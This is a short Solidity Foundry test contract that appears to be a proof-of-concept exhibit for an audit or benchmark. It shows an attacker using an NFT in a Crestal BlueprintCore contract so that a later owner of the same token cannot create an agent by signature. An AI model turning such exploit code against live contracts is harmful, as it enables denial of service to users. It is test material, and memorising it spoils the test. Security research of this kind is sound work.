// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L01_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private alice;
    address private bob;
    uint256 private constant BOB_PK = 0xB0B;
    string private constant PROPOSAL = "proposal";
    string private constant URL = "https://app.crestal.network";

    function _bobProbe(bytes32 projectId, uint256 tokenId) private returns (bool) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector,
            projectId,
            PROPOSAL,
            address(0),
            URL,
            sig,
            tokenId
        );

        vm.startPrank(bob);
        bool ok = _probe("nftSigAgent", address(blueprint), data);
        vm.stopPrank();
        return ok;
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        alice = address(0xA11CE);
        bob = vm.addr(BOB_PK);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(alice, 123);
        nft.mint(bob, 124);

        bool okBefore = _bobProbe(keccak256("before"), 124);
        assertTrue(okBefore, "before probe failed");

        _attacker(alice);
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("attack"), PROPOSAL, address(0), URL, 123);

        // Simulate transfer of the already-used NFT 123 to Bob.
        nft.mint(bob, 123);

        bool okAfter = _bobProbe(keccak256("after"), 123);
        assertFalse(okAfter, "after probe succeeded");
    }
}
